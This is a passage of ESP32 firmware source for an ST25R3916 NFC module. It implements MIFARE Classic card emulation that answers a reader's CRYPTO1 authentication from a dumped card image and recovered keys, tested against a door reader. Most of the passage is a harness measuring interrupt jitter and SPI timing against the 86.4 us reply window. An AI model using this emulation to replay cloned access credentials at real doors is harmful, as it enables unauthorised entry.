    const uint32_t flags = (uint32_t)RFAL_TXRX_FLAGS_DEFAULT;   /* CRC + parity auto, AGC on */

    /* W5-E2 — MIFARE Classic: the reader's first application frame is a CRYPTO1 sector AUTH. Hand the
     * whole encrypted session (nonce -> {nr}{ar} -> {at} -> encrypted READs) to the transparent-mode
     * responder, which hardware-times its replies off the FDT grid and answers from the staged dump +
     * resolved keys. Mirrors the reader-side authenticate()/readBlock() with the role inverted. */
    if (s_emu_mode == (int)NOCSIF_NFC_EMU_MODE_CLASSIC && s_mf1 != NULL &&
        clen >= 2 && (cmd[0] == 0x60 || cmd[0] == 0x61)) {
        s_emu.frames++;
        s_emu.auth_seen++;
        RfalMf1Class::EmuCtx ec;
        memset(&ec, 0, sizeof ec);
        /* MIFARE Classic keys CRYPTO1 on the LAST 4 UID bytes for double/triple-size UIDs
         * (7-byte -> uid[3..6], 10-byte -> uid[6..9]); a 4-byte UID uses all 4. Mirrors the
         * reader (Proxmark3 mifaresim MifareSimInit: cuid = bytes_to_num(rUIDBCC2, 4)) so our
         * session keystream agrees with the reader's — else {ar}/{at} never verify on a 7B fob. */
        const uint8_t uoff = (s_emu_uid_len > 4U) ? (uint8_t)(s_emu_uid_len - 4U) : 0U;
        ec.uid         = ((uint32_t)s_emu_uid[uoff + 0] << 24) | ((uint32_t)s_emu_uid[uoff + 1] << 16) |
                         ((uint32_t)s_emu_uid[uoff + 2] << 8)  |  (uint32_t)s_emu_uid[uoff + 3];
        ec.image       = s_emu_img;
        ec.imageLen    = s_emu_img_len;
        ec.resolve     = emu_resolve_key;
        ec.resolveUser = NULL;
        /* W5-E2d iter-4: hold manual TX parity across the whole Classic exchange so the FDT-critical
         * {at}/READ replies can skip the parity-RMW burst; released (auto parity restored) right after,
         * before the listen loop's hardware anticollision answers the next reader. */
        r->rfalEmuParityHold(true);
        ReturnCode er = s_mf1->serveClassicEmu(&ec, cmd, clen, t_first);
        r->rfalEmuParityHold(false);
        s_emu.reads_served += ec.blocksServed;
        s_emu.reached_nrar += ec.reachedNrAr;   /* W5-E4: count exchanges where our nonce landed (wall #1) */
        s_emu.reached_follow += ec.reachedFollow; /* W5-E5: count exchanges where our {at} was accepted (wall #2) */
        if (ec.reachedFollow) {   /* W5-H diag: latch the post-{at} follow decode (identical each exchange) */
            s_emu.follow_bits_raw = ec.followBitsRaw;
            s_emu.follow_err      = ec.followErr;
            s_emu.cmd_clen        = ec.cmdClen;
            s_emu.cmd0            = ec.cmd0;
            s_emu.cmd1            = ec.cmd1;
        }
        if (ec.atFastPath != 0) { s_emu.at_fast = ec.atFastPath; }  /* W5-F: which {at} path ran (2=transparent/RMT) */
        if (ec.respLatencyUs != 0 &&
            (s_emu.resp_latency_us == 0 || ec.respLatencyUs < s_emu.resp_latency_us)) {
            s_emu.resp_latency_us = ec.respLatencyUs;
            s_emu.nt_dispatch_us  = ec.ntDispatchUs;   /* W5-E3: breakdown of the fastest nonce */
            s_emu.nt_crypto_us    = ec.ntCryptoUs;
            s_emu.nt_build_us     = ec.ntBuildUs;
        }
        /* W5-E5: keep the FASTEST real {at} turnaround + its paired split (the wall-#2 finding, retained
         * so an unplugged door tap reads back via emustat). at_real_us is the true FDT number. */
        if (ec.atLatRealUs != 0 &&
            (s_emu.at_real_us == 0 || ec.atLatRealUs < s_emu.at_real_us)) {
            s_emu.at_real_us     = ec.atLatRealUs;
            s_emu.at_lat_us      = ec.atLatencyUs;
            s_emu.at_compute_us  = ec.atComputeUs;
            s_emu.at_dispatch_us = ec.atDispatchUs;
        }
        if (er == ERR_NONE && (ec.authOk > 0 || ec.blocksServed > 0)) { s_emu.responded_in_time = true; }
        /* W5-E2c: reachedNrAr / reachedFollow localise which of the two FDT-critical card replies
         * (fixed `nt`, or reader-dependent `{at}`) missed its 86.4 us window; ntLat/atLat are the two
         * turnarounds. responded_in_time (session line) still means "a reply was accepted". */
        ESP_LOGW(TAG, "  E2 Classic responder: authOk=%u authFail=%u blocks=%u nt=%08X "
                      "ntLat=%u us (disp=%u crypto=%u build=%u) atCompute=%u us atLat=%u us (fast=%u) "
                      "nt_in_time=%u at_accepted=%u lat=%u us rc=%d",
                 ec.authOk, ec.authFail, ec.blocksServed, (unsigned)ec.nt,
                 ec.respLatencyUs, ec.ntDispatchUs, ec.ntCryptoUs, ec.ntBuildUs,
                 ec.atComputeUs, ec.atLatencyUs, ec.atFastPath,
                 ec.reachedNrAr, ec.reachedFollow, ec.respLatencyUs, (int)er);
        /* W5-E2d probe: where the {at} arm's microseconds go, burst by burst. atCompute (cipher) +
         * sum(atArm) should ≈ atLat; the fattest segment is the cut target for the FDT fix. */
        ESP_LOGW(TAG, "  E2 {at} arm us: irqClr=%u clrFifo=%u parityRMW=%u numTx=%u fifoLoad=%u tx=%u",
                 ec.atArmUs[0], ec.atArmUs[1], ec.atArmUs[2],
                 ec.atArmUs[3], ec.atArmUs[4], ec.atArmUs[5]);
        return;
    }

    for (;;) {
        s_emu.frames++;
        uint8_t rlen = 0;
        if (emu_build_response(cmd, clen, resp, &rlen) == EMU_END || rlen == 0) { break; }

        int64_t t_issue = esp_timer_get_time();
        int64_t lat = t_issue - t_cmd; if (lat < 0) { lat = 0; }
        uint16_t latu = (uint16_t)(lat > 65535 ? 65535 : lat);
        if (s_emu.resp_latency_us == 0 || latu < s_emu.resp_latency_us) { s_emu.resp_latency_us = latu; }

        uint16_t rxBits = 0;
        ReturnCode rr = r->rfalTransceiveBlockingTxRx(resp, rlen, rxNext, (uint16_t)sizeof rxNext,
                                                      &rxBits, flags, rfalConvMsTo1fc(20));
        if (rr != ERR_NONE) { break; }          /* reader stopped / its FDT window missed the reply */
        s_emu.responded_in_time = true;         /* reply accepted — the reader sent a follow-up frame */
        cmd   = rxNext;
        clen  = (uint16_t)(rxBits / 8U);
        t_cmd = esp_timer_get_time();
    }
}

/* ============================================================================================
 * W5-E1 — interrupt-driven listen path + response-timing harness
 * ============================================================================================ */

/* GPIO5 posedge ISR. Records the true time of the ST25R3916 IRQ edge (field-on / RX-end) so the
 * listen path can measure edge->response rather than poll-detection->response, and so a future
 * timed responder (E2) has a hardware event to react to. IRAM_ATTR + esp_timer_get_time() (itself
 * IRAM) only; it does NO SPI — reading the chip's IRQ register stays on the worker (doing SPI from
 * an ISR re-trips spi_master setup_priv_desc, see gotcha-nfc-worker-spi-psram-stack-panic). */
static void IRAM_ATTR nfc_irq_isr(void *arg)
{
    (void)arg;
    s_irq_edge_us = esp_timer_get_time();
    s_irq_edge_count++;
}

/* Hardware-timer alarm ISR. The alarm is periodic + auto-reload, so the ISR body is pure cycle-count
 * math: the spread of (actual - expected) spacing IS the interrupt-dispatch jitter the CPU exhibits
 * under the live Wi-Fi/BLE load. Same-core CCOUNT only (no cross-core compare, no driver call), so
 * it is valid and IRAM-safe. Accumulates raw cycles; ns conversion happens after it is stopped. */
static bool IRAM_ATTR nfc_tmg_alarm_isr(gptimer_handle_t t,
                                        const gptimer_alarm_event_data_t *e, void *arg)
{
    (void)t; (void)e; (void)arg;
    uint32_t now  = esp_cpu_get_cycle_count();
    uint32_t prev = s_dj_prev_ccount;
    s_dj_prev_ccount = now;
    if (s_dj_count != 0U) {                       /* skip the first (no prior reference) */
        int32_t  d  = (int32_t)(now - prev) - (int32_t)s_dj_expected_cyc;
        uint32_t ad = (d < 0) ? (uint32_t)(-d) : (uint32_t)d;
        if (ad < s_dj_min_cyc) { s_dj_min_cyc = ad; }
        if (ad > s_dj_max_cyc) { s_dj_max_cyc = ad; }
        s_dj_sum_cyc += ad;
    }
    s_dj_count++;
    return false;                                 /* no higher-priority task to wake */
}

/* Attach the GPIO5 posedge ISR (idempotent). The shared GPIO ISR service is installed with flag 0
 * (not IRAM) so this never conflicts with another owner's non-IRAM handlers; our handler is still
 * IRAM-placed to minimise its own latency contribution. RFAL's digitalRead() polling of the same
 * pin is unaffected — a level read and a posedge interrupt coexist. */
static void nfc_irq_install(void)
{
    if (s_irq_handler_added) { return; }
    esp_err_t e = gpio_install_isr_service(0);
    if (e == ESP_OK)                    { s_gpio_isr_svc_ours = true; }
    else if (e == ESP_ERR_INVALID_STATE){ s_gpio_isr_svc_ours = false; }  /* already installed elsewhere */
    else { ESP_LOGW(TAG, "  E1: gpio_install_isr_service failed (%s) — edge timing disabled",
                     esp_err_to_name(e)); return; }
    gpio_set_intr_type((gpio_num_t)NFC_PIN_IRQ, GPIO_INTR_POSEDGE);
    if (gpio_isr_handler_add((gpio_num_t)NFC_PIN_IRQ, nfc_irq_isr, NULL) == ESP_OK) {
        gpio_intr_enable((gpio_num_t)NFC_PIN_IRQ);
        s_irq_handler_added = true;
        ESP_LOGI(TAG, "  E1: GPIO%d posedge ISR armed (listen-path edge timing)", NFC_PIN_IRQ);
    } else {
        ESP_LOGW(TAG, "  E1: gpio_isr_handler_add(GPIO%d) failed — edge timing disabled", NFC_PIN_IRQ);
    }
}

/* Detach the GPIO5 ISR; leave the shared service installed (removing it would drop other owners'
 * handlers, and re-installing it is idempotent next session). */
static void nfc_irq_uninstall(void)
{
    if (!s_irq_handler_added) { return; }
    gpio_intr_disable((gpio_num_t)NFC_PIN_IRQ);
    gpio_isr_handler_remove((gpio_num_t)NFC_PIN_IRQ);
    gpio_set_intr_type((gpio_num_t)NFC_PIN_IRQ, GPIO_INTR_DISABLE);
    s_irq_handler_added = false;
}

/* Self-calibrate the CPU-cycle clock against esp_timer (DFS-robust: works at whatever frequency the
 * core is actually running). Returns MHz (cycles per microsecond). */
static uint32_t nfc_calibrate_cpu_mhz(void)
{
    uint32_t c0 = esp_cpu_get_cycle_count();
    int64_t  t0 = esp_timer_get_time();
    while ((esp_timer_get_time() - t0) < 5000) { /* busy ~5 ms */ }
    uint32_t c1 = esp_cpu_get_cycle_count();
    int64_t  t1 = esp_timer_get_time();
    int64_t  dt = t1 - t0;
    if (dt <= 0) { return 240U; }                 /* sane fallback */
    uint32_t mhz = (uint32_t)(((uint64_t)(c1 - c0)) / (uint64_t)dt);
    if (mhz < 40U || mhz > 480U) { mhz = 240U; }
    return mhz;
}

/* W5-E1 timing harness. Runs once per emulation session, before listen is armed, under the ambient
 * load the Emulating screen runs in (Wi-Fi/BLE live, PSRAM in use). Measures three things and writes
 * the honest verdict into s_timing + the serial log. Must be called with the SD/SPI3 lock held and
 * s_reader valid. Keeps its stack footprint tiny (worker stack is a fixed 6 KB internal BSS). */
#define NFC_TMG_ALARM_US    200U     /* alarm period (µs) */
#define NFC_TMG_SAMPLES     500U     /* ≈100 ms window of dispatch-jitter samples */
#define NFC_TMG_SPI_ITERS   200U     /* SPI round-trip samples */
static void nfc_timing_probe(RfalRfST25R3916Class *r)
{
    uint32_t mhz = nfc_calibrate_cpu_mhz();

    /* ---- (1) interrupt-dispatch jitter via a periodic hardware-timer alarm ISR -------------- */
    s_dj_count = 0; s_dj_prev_ccount = 0; s_dj_sum_cyc = 0;
    s_dj_min_cyc = 0xFFFFFFFFU; s_dj_max_cyc = 0;
    s_dj_expected_cyc = mhz * NFC_TMG_ALARM_US;

    gptimer_handle_t tmr = NULL;
    gptimer_config_t tcfg = {};
    tcfg.clk_src       = GPTIMER_CLK_SRC_DEFAULT;
    tcfg.direction     = GPTIMER_COUNT_UP;
    tcfg.resolution_hz = 1000000U;                /* 1 µs tick — only used to schedule the alarm */
    bool dj_ok = false;
    if (gptimer_new_timer(&tcfg, &tmr) == ESP_OK) {
        gptimer_event_callbacks_t cbs = {};
        cbs.on_alarm = nfc_tmg_alarm_isr;
        gptimer_alarm_config_t acfg = {};
        acfg.alarm_count = NFC_TMG_ALARM_US;
        acfg.reload_count = 0;
        acfg.flags.auto_reload_on_alarm = true;
        if (gptimer_register_event_callbacks(tmr, &cbs, NULL) == ESP_OK &&
            gptimer_set_alarm_action(tmr, &acfg) == ESP_OK &&
            gptimer_enable(tmr) == ESP_OK &&
            gptimer_start(tmr) == ESP_OK) {
            int64_t t0 = esp_timer_get_time();
            while (s_dj_count < NFC_TMG_SAMPLES && (esp_timer_get_time() - t0) < 500000) {
                vTaskDelay(pdMS_TO_TICKS(5));     /* let the alarm ISR fire under live load */
            }
            gptimer_stop(tmr);
            gptimer_disable(tmr);
            dj_ok = (s_dj_count > 1U);
        }
        gptimer_del_timer(tmr);
    }

    /* ---- (2) worst worker-core preemption gap over a short spin window ----------------------- */
    uint32_t stall_max_cyc = 0;
    {
        uint32_t last = esp_cpu_get_cycle_count();
        int64_t  t0   = esp_timer_get_time();
        while ((esp_timer_get_time() - t0) < 30000) {   /* ~30 ms */
            uint32_t now = esp_cpu_get_cycle_count();
            uint32_t gap = now - last;                   /* same-core, wraps cleanly in uint32 */
            if (gap > stall_max_cyc) { stall_max_cyc = gap; }
            last = now;
        }
    }

    /* ---- (3) one ST25R3916 register round-trip over the shared SPI3 bus, under load ---------- */
    uint32_t spi_min_cyc = 0xFFFFFFFFU, spi_max_cyc = 0, spi_n = 0;
    uint64_t spi_sum_cyc = 0;
    if (nocsif_sdcard_lock(1500)) {                      /* hold the bus only for this section */
        for (uint32_t i = 0; i < NFC_TMG_SPI_ITERS; i++) {
            uint8_t rev = 0;
            uint32_t a = esp_cpu_get_cycle_count();
            bool ok = r->st25r3916CheckChipID(&rev);     /* single IC_IDENTITY read */
            uint32_t b = esp_cpu_get_cycle_count();
            if (!ok) { continue; }
            uint32_t d = b - a;
            if (d < spi_min_cyc) { spi_min_cyc = d; }
            if (d > spi_max_cyc) { spi_max_cyc = d; }
            spi_sum_cyc += d;
            spi_n++;
        }
        nocsif_sdcard_unlock();
    }

    /* ---- (3b/3c) W5-E2b FAST-PATH probe: the SAME SPI3 bus, but the way a tight responder would
     *      actually drive it in the FDT window — bus acquired ONCE for the whole burst, manual CS
     *      toggled per op, raw polling_transmit, NO per-op acquire/release and NO RFAL wrapper. This
     *      isolates the true per-transaction floor from the ~82 us full-stack cost that (3) measures
     *      (that one re-acquires the bus and re-enters RFAL every read). (3b) = a 2-byte register/
     *      status read (SPI_TRANS_USE_*DATA, no DMA); (3c) = a 16-byte FIFO-style read over a
     *      transient internal-DMA buffer. The answer to "is a timed reply physically possible on this
     *      platform if we stop paying the driver tax" is 3b + 3c + 3b (status + FIFO drain + TX-arm). */
    uint32_t fp_min_cyc = 0xFFFFFFFFU, fp_max_cyc = 0, fp_n = 0; uint64_t fp_sum_cyc = 0;   /* 2-byte */
    uint32_t ff_min_cyc = 0xFFFFFFFFU, ff_max_cyc = 0, ff_n = 0; uint64_t ff_sum_cyc = 0;   /* 16-byte */
    if (s_spi_dev != NULL && nocsif_sdcard_lock(1500)) {
        uint8_t *dmabuf = (uint8_t *)heap_caps_aligned_alloc(4, 32, MALLOC_CAP_DMA | MALLOC_CAP_INTERNAL);
        /* spi_device_acquire_bus only supports portMAX_DELAY (a finite timeout is rejected with
         * "acquire finite time not supported"); we already hold nocsif_sdcard_lock, so SPI3 is ours. */
        if (spi_device_acquire_bus(s_spi_dev, portMAX_DELAY) == ESP_OK) {
            for (uint32_t i = 0; i < NFC_TMG_SPI_ITERS; i++) {   /* (3b) 2-byte register read */
                spi_transaction_t tx = {};
                tx.flags = SPI_TRANS_USE_TXDATA | SPI_TRANS_USE_RXDATA;
                tx.length = 16; tx.rxlength = 16; tx.tx_data[0] = 0x40; tx.tx_data[1] = 0x00;
                uint32_t a = esp_cpu_get_cycle_count();
                gpio_set_level((gpio_num_t)NFC_PIN_CS, 0);
                esp_err_t e = spi_device_polling_transmit(s_spi_dev, &tx);
                gpio_set_level((gpio_num_t)NFC_PIN_CS, 1);
                uint32_t b = esp_cpu_get_cycle_count();
                if (e != ESP_OK) { continue; }
                uint32_t d = b - a;
                if (d < fp_min_cyc) { fp_min_cyc = d; } if (d > fp_max_cyc) { fp_max_cyc = d; }
                fp_sum_cyc += d; fp_n++;
            }
            if (dmabuf != NULL) {
                for (uint32_t i = 0; i < NFC_TMG_SPI_ITERS; i++) {   /* (3c) 16-byte FIFO-style read */
                    spi_transaction_t tx = {};
                    tx.length = 16 * 8; tx.rxlength = 16 * 8; tx.tx_buffer = dmabuf; tx.rx_buffer = dmabuf;
                    dmabuf[0] = 0x9F;   /* FIFO-read-ish mode byte; value irrelevant to timing */
                    uint32_t a = esp_cpu_get_cycle_count();
                    gpio_set_level((gpio_num_t)NFC_PIN_CS, 0);
                    esp_err_t e = spi_device_polling_transmit(s_spi_dev, &tx);
                    gpio_set_level((gpio_num_t)NFC_PIN_CS, 1);
                    uint32_t b = esp_cpu_get_cycle_count();
                    if (e != ESP_OK) { continue; }
                    uint32_t d = b - a;
                    if (d < ff_min_cyc) { ff_min_cyc = d; } if (d > ff_max_cyc) { ff_max_cyc = d; }
                    ff_sum_cyc += d; ff_n++;
                }
            }
            spi_device_release_bus(s_spi_dev);
        }
        if (dmabuf != NULL) { heap_caps_free(dmabuf); }
        nocsif_sdcard_unlock();
    }

    /* ---- (3d) W5-E2b BARE-METAL probe: the SAME SPI3 bus, driven straight through the GPSPI3
     *      peripheral registers via the low-level HAL (hal/spi_ll.h) instead of spi_master's
     *      spi_device_polling_transmit. This strips the ~33 us irreducible driver per-call tax that
     *      (3b/3c) measured — descriptor setup + hw reconfig + the queue dance — down to a handful of
     *      volatile register writes + a poll, the way the Flipper (same ST25R3916, dedicated bus, bare
     *      metal) hits the 86.4 us FDT grid. We still hold nocsif_sdcard_lock AND acquire the spi_master
     *      bus once, then issue a single ordinary polling transfer (CS kept HIGH — the chip ignores it)
     *      so spi_master applies this device's clock (5 MHz) + SPI mode 1 to the peripheral; after that
     *      we never touch clock/mode, only the per-op data path. THIS IS THE GATE: if the per-op floor
     *      here is not well under ~20 us, bare-metal can't fit the window either and the responder path
     *      is off the table. Numbers are in ns for sub-us resolution. (3d-r) = 2-byte register read,
     *      (3d-f) = 16-byte FIFO-depth read; response floor = reg + FIFO + reg (status + drain + TX-arm). */
    uint32_t bm_min_cyc = 0xFFFFFFFFU, bm_max_cyc = 0, bm_n = 0; uint64_t bm_sum_cyc = 0;   /* 2-byte */
    uint32_t bf_min_cyc = 0xFFFFFFFFU, bf_max_cyc = 0, bf_n = 0; uint64_t bf_sum_cyc = 0;   /* 16-byte */
    uint8_t  bm_chipid = 0; bool bm_chipid_valid = false;   /* W5-E2b: bare-metal DATA correctness check */
    if (s_spi_dev != NULL && nocsif_sdcard_lock(1500)) {
        if (spi_device_acquire_bus(s_spi_dev, portMAX_DELAY) == ESP_OK) {
            /* Warm-up: one ordinary polling transfer so spi_master applies s_spi_dev's clock + mode to
             * the peripheral. CS held high throughout -> the ST25R3916 never sees these 8 clocks. */
            spi_transaction_t warm = {};
            warm.flags = SPI_TRANS_USE_TXDATA; warm.length = 8; warm.tx_data[0] = 0x00;
            gpio_set_level((gpio_num_t)NFC_PIN_CS, 1);
            (void)spi_device_polling_transmit(s_spi_dev, &warm);

            spi_dev_t *hw = SPI_LL_GET_HW(NFC_SPI_HOST);
            if (hw != NULL) {
                /* One-time full-duplex, single-line config; clock inherited from the warm-up. Mode is set
                 * EXPLICITLY (ST25R3916 = SPI mode 1) so the measure never depends on whatever CPOL/CPHA a
                 * prior device left on the peripheral — the same reason enterFastMode() sets it. */
                spi_ll_disable_int(hw);
                spi_ll_master_set_mode(hw, 1);
                spi_ll_set_half_duplex(hw, false);
                spi_ll_set_sio_mode(hw, 0);
                spi_line_mode_t lm; lm.cmd_lines = 1; lm.addr_lines = 1; lm.data_lines = 1;
                spi_ll_master_set_line_mode(hw, lm);
                spi_ll_set_command_bitlen(hw, 0);
                spi_ll_set_addr_bitlen(hw, 0);
                spi_ll_set_dummy(hw, 0);
                spi_ll_enable_mosi(hw, 1);
                spi_ll_enable_miso(hw, 1);
                /* CRITICAL (matches enterFastMode): the SPI3 bus is DMA-enabled, so spi_master left the
                 * peripheral in DMA mode. Switch to CPU data-buffer mode or every bare-metal RX lands in
                 * the DMA FIFO and reads back 0x00 (the clocks still complete, so timing looks fine). */
                spi_ll_dma_tx_enable(hw, 0);
                spi_ll_dma_rx_enable(hw, 0);
                spi_ll_cpu_tx_fifo_reset(hw);
                spi_ll_cpu_rx_fifo_reset(hw);
                uint8_t txb[16] = {0}, rxb[16] = {0};
                /* W5-E2b DATA correctness check (the timing loops below only measure op COST): read
                 * IC_IDENTITY (reg 0x3F) straight through this bare-metal path ONCE. A healthy
                 * ST25R3916(B) returns its chip type in bits[7:3] (0x28 or 0x30); 0x00/0xFF here means the
                 * fast path is clocking data on the wrong edge/order even though its timing "passes" the
                 * gate — which would silently break the listen/AUTH exchange. No reader needed. */
                txb[0] = (uint8_t)(0x3FU | 0x40U); txb[1] = 0x00U;   /* reg-read opcode for IC_IDENTITY */
                memset(rxb, 0, sizeof rxb);
                gpio_set_level((gpio_num_t)NFC_PIN_CS, 0);
                spi_ll_set_mosi_bitlen(hw, 16); spi_ll_set_miso_bitlen(hw, 16);
                spi_ll_write_buffer(hw, txb, 16);
                spi_ll_clear_int_stat(hw);
                spi_ll_apply_config(hw);
                spi_ll_user_start(hw);
                while (!spi_ll_usr_is_done(hw)) { }
                spi_ll_read_buffer(hw, rxb, 16);
                gpio_set_level((gpio_num_t)NFC_PIN_CS, 1);
                bm_chipid = rxb[1]; bm_chipid_valid = true;
                /* Time each op inside a critical section so the number is the TRUE hardware op cost,
                 * not op+preemption. (A raw, non-critical loop reported a clean min but a 84 ms mean /
                 * 4 s max — the worker got starved for ms-to-s mid-loop under WiFi/BLE. That jitter is
                 * exactly why the responder runs preemption-controlled on core 1; here we just want the
                 * floor.) Each section is ≤~110 us, so interrupts-off bursts stay short. */
                portMUX_TYPE mux = portMUX_INITIALIZER_UNLOCKED;
                for (uint32_t i = 0; i < NFC_TMG_SPI_ITERS; i++) {   /* (3d-r) 2-byte register read */
                    txb[0] = (uint8_t)(0x00U | (1U << 6)); txb[1] = 0x00U;   /* READ_MODE | reg 0x00 */
                    taskENTER_CRITICAL(&mux);
                    uint32_t a = esp_cpu_get_cycle_count();
                    gpio_set_level((gpio_num_t)NFC_PIN_CS, 0);
                    spi_ll_set_mosi_bitlen(hw, 16); spi_ll_set_miso_bitlen(hw, 16);
                    spi_ll_write_buffer(hw, txb, 16);
                    spi_ll_clear_int_stat(hw);
                    spi_ll_apply_config(hw);
                    spi_ll_user_start(hw);
                    while (!spi_ll_usr_is_done(hw)) { }
                    spi_ll_read_buffer(hw, rxb, 16);
                    gpio_set_level((gpio_num_t)NFC_PIN_CS, 1);
                    uint32_t b = esp_cpu_get_cycle_count();
                    taskEXIT_CRITICAL(&mux);
                    uint32_t d = b - a;
                    if (d < bm_min_cyc) { bm_min_cyc = d; } if (d > bm_max_cyc) { bm_max_cyc = d; }
                    bm_sum_cyc += d; bm_n++;
                }
                for (uint32_t i = 0; i < NFC_TMG_SPI_ITERS; i++) {   /* (3d-f) 16-byte FIFO read */
                    memset(txb, 0, sizeof txb); txb[0] = 0x9FU;   /* ST25R3916 FIFO_READ mode byte */
                    taskENTER_CRITICAL(&mux);
                    uint32_t a = esp_cpu_get_cycle_count();
                    gpio_set_level((gpio_num_t)NFC_PIN_CS, 0);
                    spi_ll_set_mosi_bitlen(hw, 16 * 8); spi_ll_set_miso_bitlen(hw, 16 * 8);
                    spi_ll_write_buffer(hw, txb, 16 * 8);
                    spi_ll_clear_int_stat(hw);
                    spi_ll_apply_config(hw);
                    spi_ll_user_start(hw);
                    while (!spi_ll_usr_is_done(hw)) { }
                    spi_ll_read_buffer(hw, rxb, 16 * 8);
                    gpio_set_level((gpio_num_t)NFC_PIN_CS, 1);
                    uint32_t b = esp_cpu_get_cycle_count();
                    taskEXIT_CRITICAL(&mux);
                    uint32_t d = b - a;
                    if (d < bf_min_cyc) { bf_min_cyc = d; } if (d > bf_max_cyc) { bf_max_cyc = d; }
                    bf_sum_cyc += d; bf_n++;
                }
                /* Hand-back: re-enable the trans-done interrupt disabled above. spi_master sets it ONCE
                 * (spi_hal_init at bus init) and never again, while sdspi's data phase uses the
                 * interrupt-driven spi_device_transmit (queue + portMAX_DELAY wait). Left off, the NEXT SD
                 * block read/write on SPI3 waits forever for an ISR that never fires — observed as the
                 * Emulate -> Stop -> Emulate freeze: taskLVGL blocked in the saved-dump reload, both cores
                 * idle, task-WDT on taskLVGL 8 s later. (DMA mode is re-armed by spi_master per transfer.) */
                spi_ll_enable_int(hw);
            }
            spi_device_release_bus(s_spi_dev);
        }
        nocsif_sdcard_unlock();
    }

    /* ---- convert + publish ------------------------------------------------------------------- */
    nocsif_nfc_timing_t t = {};
    t.cpu_mhz    = mhz;
    t.edge_count = s_irq_edge_count;
    t.free_intdma = (uint32_t)heap_caps_get_largest_free_block(MALLOC_CAP_INTERNAL | MALLOC_CAP_DMA);
    if (dj_ok) {
        t.dj_samples = s_dj_count - 1U;              /* first sample was skipped */
        t.dj_min_ns  = (uint32_t)(((uint64_t)s_dj_min_cyc * 1000ULL) / mhz);
        t.dj_max_ns  = (uint32_t)(((uint64_t)s_dj_max_cyc * 1000ULL) / mhz);
        t.dj_mean_ns = (t.dj_samples ? (uint32_t)(((s_dj_sum_cyc * 1000ULL) / mhz) / t.dj_samples) : 0U);
        t.meets_400ns = (t.dj_max_ns <= 400U);
    }
    t.stall_max_us = (uint32_t)(((uint64_t)stall_max_cyc) / mhz);
    if (spi_n) {
        t.spi_samples = spi_n;
        t.spi_min_us  = (uint32_t)(((uint64_t)spi_min_cyc) / mhz);
        t.spi_max_us  = (uint32_t)(((uint64_t)spi_max_cyc) / mhz);
        t.spi_mean_us = (uint32_t)(((spi_sum_cyc) / mhz) / spi_n);
    }
    t.valid = true;
    s_timing = t;

    ESP_LOGW(TAG, "==== W5-E1 LISTEN-PATH TIMING (CPU %u MHz, int-DMA free %u B) ====",
             t.cpu_mhz, t.free_intdma);
    ESP_LOGW(TAG, "  IRQ dispatch jitter: min %u / mean %u / max %u ns  (n=%u) -> %s +/-400 ns",
             t.dj_min_ns, t.dj_mean_ns, t.dj_max_ns, t.dj_samples,
             t.meets_400ns ? "MEETS" : "EXCEEDS");
    ESP_LOGW(TAG, "  worker-core worst stall: %u us", t.stall_max_us);
    ESP_LOGW(TAG, "  SPI3 register round-trip: min %u / mean %u / max %u us  (n=%u)",
             t.spi_min_us, t.spi_mean_us, t.spi_max_us, t.spi_samples);
    ESP_LOGW(TAG, "  FDT budget = 86.4 us; a timed reply needs >= IRQ-read + FIFO-read + TX-arm "
             "(~3x SPI round-trip = ~%u us floor) -> software-timed response %s fit the grid",
             (uint32_t)(t.spi_mean_us * 3U), (t.spi_mean_us * 3U <= 86U) ? "could" : "cannot");
    if (fp_n) {
        uint32_t fmin = fp_min_cyc / mhz, fmax = fp_max_cyc / mhz, fmean = (uint32_t)(fp_sum_cyc / mhz) / fp_n;
        ESP_LOGW(TAG, "  E2b FAST (bus held once, manual CS, no RFAL) 2-byte reg read: "
                      "min %u / mean %u / max %u us (n=%u)", fmin, fmean, fmax, fp_n);
        if (ff_n) {
            uint32_t gmin = ff_min_cyc / mhz, gmax = ff_max_cyc / mhz, gmean = (uint32_t)(ff_sum_cyc / mhz) / ff_n;
            uint32_t floor_us = fmean + gmean + fmean;   /* status-read + FIFO-drain + TX-arm */
            ESP_LOGW(TAG, "  E2b FAST 16-byte FIFO read: min %u / mean %u / max %u us (n=%u)",
                     gmin, gmean, gmax, ff_n);
            ESP_LOGW(TAG, "  E2b response floor (status + FIFO + TX-arm) = ~%u us vs 86.4 us FDT -> %s "
                          "(worst-case ~%u us)", floor_us, (floor_us <= 86U) ? "FITS the grid" : "still over",
                     fmax + gmax + fmax);
        }
    }
    if (bm_n) {
        uint32_t rmin = (uint32_t)(((uint64_t)bm_min_cyc * 1000ULL) / mhz);
        uint32_t rmax = (uint32_t)(((uint64_t)bm_max_cyc * 1000ULL) / mhz);
        uint32_t rmean = (uint32_t)(((bm_sum_cyc * 1000ULL) / mhz) / bm_n);
        ESP_LOGW(TAG, "  E2b BARE-METAL (spi_ll, GPSPI3 direct, bus held, manual CS) 2-byte reg read: "
                      "min %u / mean %u / max %u ns (n=%u)", rmin, rmean, rmax, bm_n);
        if (bf_n) {
            uint32_t fmin = (uint32_t)(((uint64_t)bf_min_cyc * 1000ULL) / mhz);
            uint32_t fmax = (uint32_t)(((uint64_t)bf_max_cyc * 1000ULL) / mhz);
            uint32_t fmean = (uint32_t)(((bf_sum_cyc * 1000ULL) / mhz) / bf_n);
            uint32_t floor_ns = rmean + fmean + rmean;         /* status-read + FIFO-drain + TX-arm */
            uint32_t floor_wc = rmax + fmax + rmax;
            ESP_LOGW(TAG, "  E2b BARE-METAL 16-byte FIFO read: min %u / mean %u / max %u ns (n=%u)",
                     fmin, fmean, fmax, bf_n);
            ESP_LOGW(TAG, "  E2b BARE-METAL response floor (status + FIFO + TX-arm) = ~%u ns (%u.%u us) "
                          "vs 86400 ns FDT -> %s (worst-case ~%u ns)", floor_ns, floor_ns / 1000U,
                     (floor_ns % 1000U) / 100U, (floor_ns <= 86400U) ? "FITS the grid" : "still over", floor_wc);
            ESP_LOGW(TAG, "  ==== E2b GATE: bare-metal 2-byte reg op mean %u ns -> %s (target well under "
                          "20000 ns/op) ====", rmean, (rmean < 20000U) ? "PASS — build the responder"
                                                                        : "FAIL — platform wall, stop");
        }
    }
    if (bm_chipid_valid) {
        bool ok = ((bm_chipid & 0xF8U) == 0x28U) || ((bm_chipid & 0xF8U) == 0x30U);
        ESP_LOGW(TAG, "  ==== E2b BARE-METAL DATA CHECK: IC_IDENTITY=0x%02X -> %s ====", bm_chipid,
                 ok ? "CORRECT (type matches ST25R3916/B — fast path clocks data right)"
                    : "WRONG (garbage — fast path clocks data on the wrong edge/order)");
    }
}

/* ---- IDLE-confirmed yield for the prio-19 emulation loop ------------------------------------------------
